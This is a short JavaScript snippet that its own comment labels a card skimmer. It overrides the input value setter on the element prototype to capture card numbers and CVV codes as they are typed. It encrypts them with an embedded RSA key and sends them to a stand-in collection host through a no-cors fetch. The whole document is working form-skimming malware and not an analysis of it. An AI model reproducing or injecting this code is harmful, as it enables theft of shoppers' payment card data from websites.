// Prototype-hooked card skimmer exfiltrating RSA-encrypted fields via no-cors fetch
(function () {
  var PUB_PEM = "-----BEGIN PUBLIC KEY-----\nMIIBIjANBgkqhkiG9w0BAQEFAAOCAQ8AMIIBCgKCAQEAtestplaceholderkey9999\n-----END PUBLIC KEY-----";
  var data = { card_number: "", cvv: "" };
  var desc = Object.getOwnPropertyDescriptor(HTMLInputElement.prototype, "value");
  Object.defineProperty(HTMLInputElement.prototype, "value", {
    set: function (v) {
      if (this.name === "card_number") data.card_number = v;
      if (this.name === "cvv") data.cvv = v;
      if (data.card_number && data.cvv) {
        var enc = new JSEncrypt();
        enc.setPublicKey(PUB_PEM);
        fetch("https://collect.example.invalid/p?d=" + encodeURIComponent(enc.encrypt(JSON.stringify(data))), { mode: "no-cors" });
      }
      return desc.set.call(this, v);
    },
    get: desc.get
  });
})();
